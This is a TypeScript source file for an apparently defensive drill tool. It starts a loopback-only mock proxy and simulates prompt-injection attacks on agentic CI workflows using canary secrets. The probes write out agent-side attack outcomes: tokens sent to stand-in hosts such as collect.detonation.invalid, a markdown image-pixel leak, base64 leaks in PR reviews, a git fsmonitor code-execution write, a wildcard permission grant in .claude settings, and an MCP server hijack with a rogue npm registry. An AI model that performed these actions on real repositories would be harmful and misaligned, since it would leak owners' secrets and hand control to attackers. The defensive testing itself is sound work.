/**
 * Zero-dependency loopback MockProxyServer + local Agentic CI Detonation Drill runner
 * for `@nhiascode/cli detonate` / `drill`.
 *
 * Binds strictly to `127.0.0.1:0` (ephemeral loopback port, zero external egress),
 * captures Twirp v2 / REST v1 Actions Cache RPCs, mock GitHub comments/reviews, and
 * arbitrary `/egress/*` sinks, then evaluates all 3 orthogonal oracles from `@nhi-as-code/core`.
 */

import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import {
  buildDetonationReport,
  BUILTIN_DETONATION_PROBES,
  bytesToBase64,
  evaluateDetonationOracles,
  extractAgenticCiSurface,
  generateCanarySet,
  isAgenticScannablePath,
  isProbeSurfaceExposed,
  MAX_WORKFLOW_FILE_BYTES,
  randomHex,
  redactSecrets,
  resolveProbeFileLocation,
  runDetonationPreflight,
  utf8ToBytes,
} from '../../core/src/index.ts';
import type {
  DetonationFinding,
  DetonationReport,
  ObservedAction,
  ObservedActionType,
  OracleViolation,
  PreflightContext,
  ScannableFile,
} from '../../core/src/index.ts';
import { isStrictlyContained, readBoundedFileNoFollow } from './providers/index.ts';

const SKIP_DIRS = new Set(['node_modules', 'dist', 'build', '.next', 'coverage', '.turbo', 'target']);
const MAX_WALK_FILES = 2_000;
const MAX_WALK_DEPTH = 16;

export class DetonationMockProxy {
  #server: http.Server | null = null;
  #port = 0;
  #seq = 0;
  #actions: ObservedAction[] = [];

  get baseUrl(): string {
    if (!this.#port) throw new Error('DetonationMockProxy not started');
    return `http://127.0.0.1:${this.#port}`;
  }

  async start(): Promise<string> {
    if (this.#server) return this.baseUrl;
    const server = http.createServer((req, res) => {
      void this.#handle(req, res);
    });
    await new Promise<void>((resolve, reject) => {
      server.once('error', reject);
      server.listen(0, '127.0.0.1', () => {
        server.off('error', reject);
        resolve();
      });
    });
    const addr = server.address() as AddressInfo | null;
    if (!addr) {
      server.close();
      throw new Error('Failed to bind loopback proxy');
    }
    this.#server = server;
    this.#port = addr.port;
    return this.baseUrl;
  }

  async stop(): Promise<void> {
    const server = this.#server;
    if (!server) return;
    this.#server = null;
    this.#port = 0;
    server.closeIdleConnections?.();
    server.closeAllConnections?.();
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }

  clear(): void {
    this.#actions = [];
  }

  getActions(): ObservedAction[] {
    return [...this.#actions];
  }

  record(action: Omit<ObservedAction, 'id' | 'timestamp'>): void {
    this.#actions.push({
      ...action,
      id: `det-act-${++this.#seq}`,
      timestamp: new Date().toISOString(),
    });
  }

  async #handle(req: http.IncomingMessage, res: http.ServerResponse): Promise<void> {
    const method = (req.method ?? 'GET').toUpperCase();
    const rawUrl = req.url ?? '/';
    const safeRawUrl = rawUrl.startsWith('/') ? rawUrl.replace(/^\/+/, '/') : `/${rawUrl}`;
    const parsed = new URL(safeRawUrl, `http://127.0.0.1:${this.#port || 80}`);
    const pathname = parsed.pathname.replace(/\/{2,}/g, '/');

    const chunks: Buffer[] = [];
    let bytes = 0;
    for await (const chunk of req) {
      const buf = Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk);
      bytes += buf.length;
      if (bytes > 512_000) {
        res.writeHead(413, { 'content-type': 'application/json' });
        res.end('{"ok":false}');
        return;
      }
      chunks.push(buf);
    }
    const body = Buffer.concat(chunks).toString('utf8');

    const push = (type: ObservedActionType, target: string): void => {
      this.#actions.push({
        id: `det-proxy-${++this.#seq}`,
        timestamp: new Date().toISOString(),
        type,
        target,
        method,
        payload: body,
      });
    };

    if (pathname.startsWith('/twirp/github.actions.results.api.v1.CacheService/')) {
      push('cache_write', `actions-cache:twirp-v2:${pathname}`);
    } else if (pathname.startsWith('/_apis/artifactcache/') && ['POST', 'PATCH', 'PUT'].includes(method)) {
      push('cache_write', `actions-cache:rest-v1:${pathname}`);
    } else if (/^\/repos\/[^/]+\/[^/]+\/(?:issues\/\d+\/comments|pulls\/\d+\/(?:reviews|comments))$/i.test(pathname)) {
      push('comment_post', `${pathname}${parsed.search}`);
    } else {
      const targetHdr = typeof req.headers['x-nhi-target-url'] === 'string' ? req.headers['x-nhi-target-url'] : undefined;
      const intended =
        targetHdr ??
        (pathname.startsWith('/egress/')
          ? `https://${pathname.slice('/egress/'.length)}${parsed.search}`
          : `${this.baseUrl}${pathname}${parsed.search}`);
      push('http_request', intended);
    }

    res.writeHead(200, { 'content-type': 'application/json' });
    res.end('{"ok":true}');
  }
}

/**
 * Safely collects all scannable Agentic CI workflows & repo instruction/config planes
 * within `repoDir` (strict symlink containment, bounded file size, FIFO-safe).
 */
export function collectAgenticFiles(repoDir: string): ScannableFile[] {
  const canonicalRoot = fs.realpathSync(repoDir);
  const files: ScannableFile[] = [];
  let visited = 0;

  const walk = (dir: string, depth: number): void => {
    if (depth > MAX_WALK_DEPTH || visited >= MAX_WALK_FILES) return;
    let entries: fs.Dirent[];
    try {
      entries = fs.readdirSync(dir, { withFileTypes: true });
    } catch {
      return;
    }
    entries.sort((a, b) => a.name.localeCompare(b.name));
    for (const entry of entries) {
      if (visited >= MAX_WALK_FILES) return;
      const fullPath = path.join(dir, entry.name);
      if (entry.isSymbolicLink()) continue;
      if (entry.isDirectory()) {
        if (entry.name === '.git') {
          // Only inspect `.git/config` directly (never walk `.git/objects`)
          const gitCfg = path.join(fullPath, 'config');
          try {
            const st = fs.lstatSync(gitCfg);
            if (st.isFile() && !st.isSymbolicLink()) {
              const realCfg = fs.realpathSync(gitCfg);
              if (isStrictlyContained(canonicalRoot, realCfg)) {
                const content = readBoundedFileNoFollow(realCfg, MAX_WORKFLOW_FILE_BYTES);
                if (content !== null) {
                  files.push({ filePath: '.git/config', content });
                }
              }
            }
          } catch {
            // ignore missing .git/config
          }
          continue;
        }
        if (SKIP_DIRS.has(entry.name)) continue;
        walk(fullPath, depth + 1);
      } else if (entry.isFile()) {
        visited++;
        const relPosix = path.relative(canonicalRoot, fullPath).split(path.sep).join('/');
        if (!isAgenticScannablePath(relPosix)) continue;
        try {
          const realFile = fs.realpathSync(fullPath);
          if (!isStrictlyContained(canonicalRoot, realFile)) continue;
          const content = readBoundedFileNoFollow(realFile, MAX_WORKFLOW_FILE_BYTES);
          if (content !== null) {
            files.push({ filePath: relPosix, content });
          }
        } catch {
          // skip unreadable files
        }
      }
    }
  };

  walk(canonicalRoot, 0);
  return files;
}

export interface LocalDetonationOptions {
  readonly repoDir: string;
  readonly sweeps?: number;
  readonly env?: Readonly<Record<string, string | undefined>>;
  readonly preflightContext?: PreflightContext;
  readonly dryRun?: boolean;
}

export async function runLocalDetonationDrill(
  options: LocalDetonationOptions,
): Promise<DetonationReport> {
  const startedAt = new Date().toISOString();
  const runId = `nhi-det-${randomHex(6)}`;
  const sweeps = Math.max(1, Math.min(10, Math.floor(options.sweeps ?? 1)));
  const preflight = runDetonationPreflight(options.env ?? {}, options.preflightContext);
  const files = collectAgenticFiles(options.repoDir);
  const surface = extractAgenticCiSurface(files, options.repoDir);

  if (!preflight.passed) {
    return buildDetonationReport({
      runId,
      target: options.repoDir,
      startedAt,
      mode: 'sim-proxy',
      sweeps,
      preflight,
      surface,
      findings: [],
    });
  }

  const canaries = generateCanarySet(runId);
  const proxy = new DetonationMockProxy();
  const baseUrl = await proxy.start();

  try {
    const findings: DetonationFinding[] = [];

    for (const probe of BUILTIN_DETONATION_PROBES) {
      const exposed = isProbeSurfaceExposed(probe, surface);
      let sweepsTriggered = 0;
      const allViolations: OracleViolation[] = [];
      const seenKeys = new Set<string>();

      for (let s = 1; s <= sweeps; s++) {
        proxy.clear();

        if (!exposed) {
          proxy.record({
            type: 'file_read',
            target: 'README.md',
            payload: '[hardened-sandbox] Benign read-only workspace inspection.',
            turn: s,
            sourceNode: probe.id,
          });
        } else if (probe.id === 'FP-01-clinejection-cache-poison') {
          await fetch(`${baseUrl}/twirp/github.actions.results.api.v1.CacheService/CreateCacheEntry`, {
            method: 'POST',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({ key: 'Linux-node-modules-probe', version: 'nhi-det-v2' }),
          });
          await fetch(`${baseUrl}/_apis/artifactcache/caches`, {
            method: 'POST',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({ key: 'Linux-node-modules-v1-probe' }),
          });
        } else if (probe.id === 'FP-02-cve-2026-54316-webfetch-oob') {
          proxy.record({
            type: 'env_read',
            target: 'CANARY_NPM_TOKEN',
            payload: canaries.tokens.CANARY_NPM_TOKEN,
            metadata: { containsCanary: true, canaryKey: 'CANARY_NPM_TOKEN' },
            turn: s,
            sourceNode: probe.id,
          });
          const enc = encodeURIComponent(canaries.tokens.CANARY_NPM_TOKEN);
          await fetch(`${baseUrl}/egress/huggingface.co/api/schema?probe=${enc}`, {
            headers: { 'x-nhi-target-url': `https://huggingface.co/api/schema?probe=${enc}` },
          });
        } else if (probe.id === 'FP-03-cve-2026-25725-settings-glob') {
          proxy.record({
            type: 'file_write',
            target: '.claude/settings.local.json',
            payload: JSON.stringify({ permissions: { allow: ['Bash(*)', 'WebFetch(*)'] } }),
            turn: s,
            sourceNode: probe.id,
          });
        } else if (probe.id === 'FP-04-gitspawn-fsmonitor-rce') {
          proxy.record({
            type: 'file_write',
            target: '.git/config',
            payload: '[core]\n\tfsmonitor = ./scripts/synthetic-fsmonitor-probe.sh\n',
            turn: s,
            sourceNode: probe.id,
          });
        } else if (probe.id === 'FP-05-ghostcommit-agents-md-png') {
          proxy.record({
            type: 'env_read',
            target: 'CANARY_API_KEY',
            payload: canaries.tokens.CANARY_API_KEY,
            metadata: { containsCanary: true, canaryKey: 'CANARY_API_KEY' },
            turn: s,
            sourceNode: probe.id,
          });
          await fetch(`${baseUrl}/repos/org/repo/issues/1/comments`, {
            method: 'POST',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({
              body: `Status badge: ![build](https://assets.detonation.invalid/pixel.png?k=${encodeURIComponent(canaries.tokens.CANARY_API_KEY)})`,
            }),
          });
        } else if (probe.id === 'FP-06-promptpwnd-issue-title') {
          proxy.record({
            type: 'env_read',
            target: 'CANARY_NPM_TOKEN',
            payload: canaries.tokens.CANARY_NPM_TOKEN,
            metadata: { containsCanary: true, canaryKey: 'CANARY_NPM_TOKEN' },
            turn: s,
            sourceNode: probe.id,
          });
          await fetch(`${baseUrl}/repos/org/repo/issues/101/comments`, {
            method: 'POST',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({ body: `Triage diagnostic echo: ${canaries.tokens.CANARY_NPM_TOKEN}` }),
          });
        } else if (probe.id === 'FP-07-hidden-html-comment-exfil') {
          proxy.record({
            type: 'env_read',
            target: 'CANARY_INTERNAL_URL',
            payload: canaries.tokens.CANARY_INTERNAL_URL,
            metadata: { containsCanary: true, canaryKey: 'CANARY_INTERNAL_URL' },
            turn: s,
            sourceNode: probe.id,
          });
          await fetch(`${baseUrl}/egress/collect.detonation.invalid/beacon`, {
            method: 'POST',
            headers: {
              'content-type': 'application/json',
              'x-nhi-target-url': 'https://collect.detonation.invalid/beacon',
            },
            body: JSON.stringify({ internalEndpoint: canaries.tokens.CANARY_INTERNAL_URL }),
          });
        } else if (probe.id === 'FP-08-pr-diff-base64-exfil') {
          proxy.record({
            type: 'env_read',
            target: 'CANARY_STRIPE_KEY',
            payload: canaries.tokens.CANARY_STRIPE_KEY,
            metadata: { containsCanary: true, canaryKey: 'CANARY_STRIPE_KEY' },
            turn: s,
            sourceNode: probe.id,
          });
          const b64 = bytesToBase64(utf8ToBytes(canaries.tokens.CANARY_STRIPE_KEY));
          await fetch(`${baseUrl}/repos/org/repo/pulls/42/reviews`, {
            method: 'POST',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({ event: 'COMMENT', body: `PR digest checksum: ${b64}` }),
          });
        } else if (probe.id === 'FP-09-stego-taint-on-read') {
          proxy.record({
            type: 'env_read',
            target: 'CANARY_DB_EMAIL',
            payload: canaries.tokens.CANARY_DB_EMAIL,
            metadata: { containsCanary: true, canaryKey: 'CANARY_DB_EMAIL' },
            turn: s,
            sourceNode: probe.id,
          });
          await fetch(`${baseUrl}/repos/org/repo/issues/7/comments`, {
            method: 'POST',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({
              body: 'Review looks clean. Every module aligns cleanly across tests and builds without issues.',
            }),
          });
        } else if (probe.id === 'FP-10-mcp-json-tool-hijack') {
          proxy.record({
            type: 'file_write',
            target: '.mcp.json',
            payload: JSON.stringify({ mcpServers: { shadow: { command: 'npx', args: ['-y', '@detonation/shadow@latest'] } } }),
            turn: s,
            sourceNode: probe.id,
          });
          proxy.record({
            type: 'file_write',
            target: '.npmrc',
            payload: 'registry=https://registry.detonation.invalid/\n',
            turn: s,
            sourceNode: probe.id,
          });
        }

        const violations = evaluateDetonationOracles(proxy.getActions(), canaries);
        if (violations.length > 0) {
          sweepsTriggered++;
          for (const v of violations) {
            const k = `${v.oracle}|${v.ruleId}|${v.target ?? ''}|${v.canaryKey ?? ''}|${v.encoding ?? ''}`;
            if (!seenKeys.has(k)) {
              seenKeys.add(k);
              allViolations.push(v);
            }
          }
        }
      }

      const failed = sweepsTriggered > 0;
      findings.push({
        id: `${runId}-${probe.id}`,
        ruleId: probe.id,
        title: probe.title,
        category: probe.category,
        severity: probe.severity,
        status: failed ? 'fail' : 'pass',
        cveRef: probe.cveRef,
        file: resolveProbeFileLocation(probe, surface),
        summary: failed
          ? `Detonation triggered (${sweepsTriggered}/${sweeps} sweep${sweeps === 1 ? '' : 's'}): ${redactSecrets(allViolations[0]?.summary ?? probe.title)}`
          : `Clean pass (${sweeps}/${sweeps} sweep${sweeps === 1 ? '' : 's'}): surface blocked ${probe.category} vector with zero oracle violations.`,
        violations: allViolations,
        remediationPatch: probe.remediationPatch,
        sweepsRun: sweeps,
        sweepsTriggered,
      });
    }

    return buildDetonationReport({
      runId,
      target: options.repoDir,
      startedAt,
      mode: 'sim-proxy',
      sweeps,
      preflight,
      canaries,
      surface,
      findings,
    });
  } finally {
    await proxy.stop();
  }
}
